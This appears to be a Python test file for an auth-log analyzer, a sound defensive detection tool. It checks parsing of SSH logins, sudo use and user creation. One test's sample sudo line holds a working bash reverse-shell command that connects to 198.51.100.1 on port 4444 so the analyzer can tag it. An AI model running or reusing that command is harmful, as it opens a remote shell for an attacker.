from app.services.log_analyzer import analyze_auth_log


def test_analyze_auth_log_detects_failed_password():
    content = "Jan 1 host sshd[1]: Failed password for root from 192.0.2.10 port 22 ssh2"
    events = analyze_auth_log(content)
    assert events[0]["event_type"] == "failed_password"
    assert events[0]["source_ip"] == "192.0.2.10"


def test_analyze_auth_log_detects_success_sudo_and_user_creation():
    content = "\n".join(
        [
            "Jan 1 host sshd[1]: Accepted password for admin from 192.0.2.10 port 22 ssh2",
            "Jan 1 host sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/sbin/useradd backup",
            "Jan 1 host useradd[2]: new user: name=backup, UID=1001, GID=1001, home=/home/backup",
        ]
    )

    events = analyze_auth_log(content)

    assert [event["event_type"] for event in events] == [
        "accepted_login",
        "sudo_activity",
        "user_created",
    ]
    assert events[1]["tags"] == ["sudo_activity"]
    assert events[0]["username"] == "admin"
    assert events[1]["command"] == "/usr/sbin/useradd backup"
    assert events[2]["username"] == "backup"


def test_analyze_auth_log_adds_secondary_tags_for_compound_events():
    content = "Jan 1 host sudo: admin : COMMAND=/bin/bash -i >& /dev/tcp/198.51.100.1/4444 0>&1"

    events = analyze_auth_log(content)

    assert events[0]["event_type"] == "sudo_activity"
    assert events[0]["tags"] == ["sudo_activity", "reverse_shell"]
